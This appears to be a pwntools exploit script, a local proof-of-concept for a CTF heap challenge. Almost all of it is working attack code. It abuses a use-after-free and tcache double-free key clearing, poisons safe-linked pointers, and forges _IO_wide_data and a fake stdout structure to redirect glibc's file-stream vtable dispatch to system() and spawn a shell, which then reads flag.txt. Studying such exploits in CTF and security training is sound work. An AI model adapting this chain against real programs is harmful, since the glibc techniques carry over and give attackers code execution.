#!/usr/bin/env python3
"""Local proof-of-concept for COMPFEST 2026 `未来日記`.

This intentionally reads the local process maps.  It proves the complete
heap-to-code-execution chain locally before the remaining no-address-leak
work needed for the network service.
"""
from pwn import *
import os


context.binary = elf = ELF('./chall-local', checksec=False)
libc = ELF('./libc.so.6', checksec=False)
context.log_level = os.environ.get('LOG', 'info')


def menu(io, n):
    io.sendlineafter(b'>> ', str(n).encode())


def add(io, idx, size):
    menu(io, 1)
    io.sendlineafter(b'idx: ', str(idx).encode())
    io.sendlineafter(b'size: ', str(size).encode())


def delete(io, idx):
    menu(io, 2)
    io.sendlineafter(b'idx: ', str(idx).encode())


def edit(io, idx, data):
    menu(io, 3)
    io.sendlineafter(b'idx: ', str(idx).encode())
    io.sendafter(b'content: ', data)


def predict(io):
    menu(io, 4)
    io.recvuntil(b'TAKE THIS: ')
    return int(io.recvline(), 16)


def main():
    io = process(elf.path)

    # Ubuntu glibc 2.42 allocates its 0x2f8-byte tcache structure first.
    # Consequently the first user allocation is heap+0x310 and its chunk
    # header is heap+0x300.
    add(io, 0, 0x408)
    secret = predict(io)
    maps = io.maps()
    heap = next(m.start for m in maps if '[heap]' in m.path)
    libc_base = next(m.start for m in maps if m.path.endswith('/libc.so.6'))
    F = heap + 0x310
    E = heap + 0x300

    assert secret == ((F >> 12) & 0xf)
    log.info(f'heap={heap:#x}, libc={libc_base:#x}, prediction={secret:x}')

    # UAF + key clearing bypasses glibc's tcache double-free check.
    delete(io, 0)
    edit(io, 0, b'\0' * 16)
    delete(io, 0)                     # bin 63: F -> F

    # Poison only the low byte.  The challenge's prediction discloses its
    # low nibble; local maps supply the other nibble for this first proof.
    encoded_E = E ^ (F >> 12)
    edit(io, 0, p8(encoded_E & 0xff))
    add(io, 1, 0x408)                 # F
    add(io, 6, 0x408)                 # E = F-0x10 (F's chunk header)

    # A separate bin holds fake _IO_wide_data and an unchecked wide vtable.
    add(io, 3, 0x3f0)
    W = heap + 0x720
    wide = flat({
        0x18: p64(0),                 # wide->_IO_write_base
        0x30: p64(0),                 # wide->_IO_buf_base
        0xe0: p64(W + 0x100),         # wide->_wide_vtable
        0x168: p64(libc_base + libc.sym.system),  # __doallocate
    }, filler=b'\0', length=0x180)
    edit(io, 3, wide)

    # E gives chunk-header control.  Reclassify F into tcache bin 62 and
    # poison that bin with the known local address of stdout.
    edit(io, 6, p64(0) + p64(0x401))
    delete(io, 1)
    edit(io, 1, b'\0' * 16)
    delete(io, 1)

    stdout = libc_base + libc.sym['_IO_2_1_stdout_']
    edit(io, 1, p64(stdout ^ (F >> 12)))
    add(io, 4, 0x3f0)                 # F
    add(io, 5, 0x3f0)                 # stdout

    # Shift the validated vtable so printf's xsputn dispatch reaches
    # _IO_wfile_overflow.  It calls the unchecked wide __doallocate slot,
    # hence system(stdout) -> system("  sh;").
    fake_stdout = flat({
        0x00: b'  sh;\0\0\0',
        0x20: p64(0),
        0x28: p64(1),
        0x88: p64(libc_base + 0x236790),  # _IO_stdfile_1_lock
        0xa0: p64(W),
        0xc0: p32(0),
        0xd8: p64(libc_base + libc.sym['_IO_wfile_jumps'] - 0x20),
    }, filler=b'\0', length=0xe0)
    edit(io, 5, fake_stdout)

    io.sendline(b'echo LOCAL_PWNED; cat flag.txt')
    proof = io.recvuntil(b'}', timeout=3)
    print(proof.decode(errors='replace'))
    io.interactive()


if __name__ == '__main__':
    main()
